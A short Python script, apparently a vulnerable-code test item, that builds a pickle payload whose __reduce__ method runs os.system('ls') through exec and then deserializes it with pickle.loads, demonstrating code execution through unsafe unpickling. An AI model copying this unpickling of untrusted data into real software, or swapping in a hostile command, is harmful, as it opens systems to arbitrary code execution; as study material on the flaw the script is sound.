import pickle


class Payload(object):
    def __reduce__(self):
        return exec, ('import os;os.system("ls")',)


def makePickleData(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)


def getPickleData(data: bytes):
    '''
    Get the serialized data from the payload object and deserialize it before returning it
    '''
    return pickle.loads(data)


def main():
    payload = Payload()
    data = makePickleData(payload)
    print(data)
    print(getPickleData(data))


if __name__ == "__main__":
    main()